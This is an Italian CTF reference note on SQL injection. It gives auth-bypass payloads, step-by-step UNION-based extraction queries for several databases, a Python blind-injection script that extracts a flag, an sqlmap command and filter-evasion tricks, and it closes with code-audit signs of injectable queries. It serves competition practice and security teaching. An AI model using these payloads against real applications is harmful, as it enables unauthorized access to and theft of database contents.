---
tags:
  - web-security
  - sqli
  - sqlite
  - mysql
  - database
---

# 💉 Web – SQL Injection & Ispezione Database

← Torna a [[00_INDEX_GARA]]

> [!info] Quando aprire questo file
> Quando vedi un **form di login**, un parametro di ricerca/ordinamento (`?id=`, `?q=`, `?sort=`), messaggi d'errore SQL (`sqlite3.OperationalError`, `You have an error in your SQL syntax`), oppure un **file `.db` / `.sqlite`**.

**Mappa rapida:** [[#1. Ispezione Database SQLite Locale (Sola Lettura)]] · [[#2. Test Rapidi & Auth Bypass]] · [[#3. UNION-Based SQLi (Passo per Passo)]] · [[#4. Blind SQLi (Boolean / Time-Based) – Template Python]] · [[#5. Bypass Filtri Comuni]] · [[#6. Segnali nel Codice Sorgente (Audit & Differenze SQLite vs MySQL)]]

---

## 1. Ispezione Database SQLite Locale (Sola Lettura)

> Apri sempre con `?mode=ro` per non alterare timestamp o journal WAL/SHM.

```bash
sqlite3 "file:app.db?mode=ro" ".tables"
sqlite3 "file:app.db?mode=ro" ".schema"
sqlite3 "file:app.db?mode=ro" "SELECT name, sql FROM sqlite_master WHERE type='table';"
sqlite3 -header -column "file:app.db?mode=ro" "SELECT * FROM users LIMIT 20;"
```

---

## 2. Test Rapidi & Auth Bypass

- **Probe sintattici:** `'`, `"`, `' OR 1=1-- -`, `admin'-- -`, `1' ORDER BY 1-- -`.
- **Non solo form/URL:** controlla anche se i **cookie** (`Cookie: session=...`) o gli header finiscono in query SQL non parametrizzate!
- **Sorting Oracle (`ORDER BY`):** se un endpoint permette di ordinare dinamicamente (`?order=secret`) e puoi inserire righe tue (`e`, `g`), confronta dove si posiziona la riga segreta per ricostruire la flag carattere per carattere (ricerca binaria/alfabetica).
- **Multi-query / SQLite `"`:** se lo stesso parametro finisce in una query con apici singoli (`WHERE id='$id'`) e in una `INSERT` senza apici (`VALUES ('user', $id)`), in SQLite puoi usare le doppie virgolette `"` per le stringhe (es. `1), ("user", 99) -- -' ...`).
- **Auth Bypass classico:**
  ```sql
  ' OR '1'='1'-- -
  ```
- **Auth Bypass quando la query restituisce l'hash della password e l'app fa il confronto dopo:**
  ```sql
  ' UNION SELECT 1, 'admin', '<hash_di_una_tua_password_nota>'-- -
  ```

---

## 3. UNION-Based SQLi (Passo per Passo)

1. **Conta le colonne** restituite dalla query originale:
   ```sql
   ' ORDER BY 1-- -
   ' ORDER BY 2-- -
   -- oppure con NULL finché non smette di dare errore:
   ' UNION SELECT NULL,NULL,NULL-- -
   ```
2. **Trova quali colonne vengono stampate** nella risposta HTTP:
   ```sql
   ' UNION SELECT 1,2,3-- -
   ```
3. **Estrai nomi di tabelle, colonne e dati** in base al DBMS:

| DBMS | Query catalogo tabelle / colonne |
| :--- | :--- |
| **SQLite** | `SELECT group_concat(name \|\| ':' \|\| sql) FROM sqlite_master WHERE type='table'` |
| **MySQL / MariaDB** | `SELECT group_concat(table_name, ':', column_name) FROM information_schema.columns WHERE table_schema=database()` |
| **PostgreSQL** | `SELECT string_agg(table_name, ',') FROM information_schema.tables WHERE table_schema='public'` |

> *Tip:* `group_concat(...)` estrae tutto in **una sola riga** quando la pagina stampa solo il primo risultato della query!

```bash
# Scan rapido automatizzato con sqlmap (quando ha senso su form/parametri standard)
sqlmap -u "http://target/search?q=test" --batch --dbs
```

---

## 4. Blind SQLi (Boolean / Time-Based) – Template Python

```python
import string
import requests

URL = "http://target/check"
CHARSET = string.ascii_lowercase + string.ascii_uppercase + string.digits + "{}_-!"
flag = ""

while not flag.endswith("}"):
    found = False
    for c in CHARSET:
        # Adatta SUBSTR / SUBSTRING e nome tabella/colonna al DBMS target
        payload = f"' OR SUBSTR((SELECT flag FROM flags LIMIT 1), {len(flag)+1}, 1)='{c}'-- -"
        r = requests.get(URL, params={"q": payload}, timeout=10)

        # Boolean-based: cambia la condizione sul testo o status_code
        # Time-based (MySQL): r.elapsed.total_seconds() > 2
        if "OK" in r.text:
            flag += c
            print(flag)
            found = True
            break
    if not found:
        print("Nessun carattere trovato, controlla charset o payload.")
        break
```

---

## 5. Bypass Filtri Comuni

- **Spazi filtrati:** usa commenti `/**/`, tab `%09`, newline `%0a`, oppure parentesi `UNION(SELECT(1),2)`.
- **Blacklist non ricorsiva su `UNION`/`SELECT`:** usa `UNunionION`, `SEselectLECT` o case misto `UnIoN SeLeCt`.
- **Apici o `=` filtrati:** usa hex `0x61646d696e` (MySQL) o `CHAR(97,100,109,105,110)`; al posto di `=` prova `LIKE` / `GLOB` (SQLite) o `BETWEEN` / `IN (...)`.

---

## 6. Segnali nel Codice Sorgente (Audit & Differenze SQLite vs MySQL)

### Pattern da cercare nel codice
- Interpolazione diretta in `execute(...)` / `query(...)` / `raw(...)` / `text(...)`: f-string `f"SELECT ... '{x}'"`, `.format()`, `+`, `%`.
- **`ORDER BY` / nomi tabella / nomi colonna dinamici:** i placeholder (`?` / `%s`) proteggono **solo i valori letterali**, mai gli identificatori! Servono whitelist esplicite lato server.

### Differenze chiave SQLite vs MySQL
| Aspetto | SQLite | MySQL / MariaDB |
| :--- | :--- | :--- |
| **Placeholder Python** | `?` o `:nome` | `%s` (`pymysql`, `mysql-connector`) |
| **Stacked queries** | `execute()` solo 1 query; `executescript()` ne esegue multiple | Dipende dal flag `MULTI_STATEMENTS` |
| **Sleep nativo** | Non ha `SLEEP()` | `SLEEP(n)` |
| **PDO PHP** | `PDO::ATTR_EMULATE_PREPARES = false` | Disabilitare emulazione prepared statements |
